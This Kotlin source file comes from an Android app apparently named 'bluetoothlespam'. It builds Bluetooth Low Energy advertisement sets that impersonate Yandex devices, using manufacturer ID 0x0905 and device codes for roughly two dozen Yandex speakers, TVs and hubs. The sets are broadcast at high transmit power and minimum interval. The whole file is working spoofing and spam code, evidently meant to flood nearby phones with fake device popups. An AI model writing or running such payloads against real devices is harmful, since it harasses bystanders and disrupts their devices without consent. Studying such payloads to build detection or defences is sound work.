package de.simon.dankelmann.bluetoothlespam.AdvertisementSetGenerators

import android.bluetooth.le.AdvertisingSetParameters
import de.simon.dankelmann.bluetoothlespam.Callbacks.GenericAdvertisingCallback
import de.simon.dankelmann.bluetoothlespam.Callbacks.GenericAdvertisingSetCallback
import de.simon.dankelmann.bluetoothlespam.Enums.AdvertiseMode
import de.simon.dankelmann.bluetoothlespam.Enums.AdvertisementSetRange
import de.simon.dankelmann.bluetoothlespam.Enums.AdvertisementSetType
import de.simon.dankelmann.bluetoothlespam.Enums.AdvertisementTarget
import de.simon.dankelmann.bluetoothlespam.Enums.PrimaryPhy
import de.simon.dankelmann.bluetoothlespam.Enums.SecondaryPhy
import de.simon.dankelmann.bluetoothlespam.Enums.TxPowerLevel
import de.simon.dankelmann.bluetoothlespam.Helpers.StringHelpers
import de.simon.dankelmann.bluetoothlespam.Models.AdvertisementSet
import de.simon.dankelmann.bluetoothlespam.Models.ManufacturerSpecificData

class YandexAdvertisementSetGenerator : IAdvertisementSetGenerator {

    // Based on payloads observed in ars2nb/blespam (MIT).
    private val _manufacturerId = 0x0905

    private val devices = mapOf(
        "1D3B" to "Yandex Station 2 (Blue)",
        "1D4B" to "Yandex Station 2 (Black)",
        "094B" to "Yandex Duo Max",
        "074B" to "Yandex Station 2",
        "054B" to "Yandex Station Lite",
        "064B" to "Yandex Station Mini 1",
        "1E4B" to "Yandex Station 3",
        "1A4B" to "Yandex TV Station 2",
        "024B" to "Yandex Station Max",
        "124B" to "Yandex Fiero Hi",
        "104B" to "Yandex Midi",
        "114B" to "Yandex Lite 2 (Black)",
        "113B" to "Yandex Lite 2 (Blue)",
        "134B" to "Yandex Station Mini 3 Pro",
        "144B" to "Yandex Camera",
        "154B" to "Yandex Station Mini 3",
        "164B" to "Yandex Street",
        "184B" to "Yandex TV Station Basic",
        "044B" to "Yandex Station Mini 2",
        "0F4B" to "Yandex Smart Display",
        "0D4B" to "Yandex TV Station",
        "0A4B" to "Yandex Hub",
        "0C4B" to "Yandex TV",
    )

    override fun getAdvertisementSets(inputData: Map<String, String>?): List<AdvertisementSet> {
        val data = inputData ?: devices
        return data.map { (hex, name) ->
            AdvertisementSet().apply {
                target = AdvertisementTarget.ADVERTISEMENT_TARGET_YANDEX
                type = AdvertisementSetType.ADVERTISEMENT_TYPE_YANDEX
                range = AdvertisementSetRange.ADVERTISEMENTSET_RANGE_CLOSE

                advertiseSettings.advertiseMode = AdvertiseMode.ADVERTISEMODE_LOW_LATENCY
                advertiseSettings.txPowerLevel = TxPowerLevel.TX_POWER_HIGH
                advertiseSettings.connectable = false
                advertiseSettings.timeout = 0

                advertisingSetParameters.legacyMode = true
                advertisingSetParameters.interval = AdvertisingSetParameters.INTERVAL_MIN
                advertisingSetParameters.txPowerLevel = TxPowerLevel.TX_POWER_HIGH
                advertisingSetParameters.primaryPhy = PrimaryPhy.PHY_LE_1M
                advertisingSetParameters.secondaryPhy = SecondaryPhy.PHY_LE_1M
                advertisingSetParameters.scanable = false
                advertisingSetParameters.connectable = false

                advertiseData.includeDeviceName = false
                advertiseData.includeTxPower = false
                advertiseData.manufacturerData.add(
                    ManufacturerSpecificData().apply {
                        manufacturerId = _manufacturerId
                        manufacturerSpecificData = StringHelpers.decodeHex(hex)
                    }
                )

                title = name
                advertisingSetCallback = GenericAdvertisingSetCallback()
                advertisingCallback = GenericAdvertisingCallback()
            }
        }
    }
}
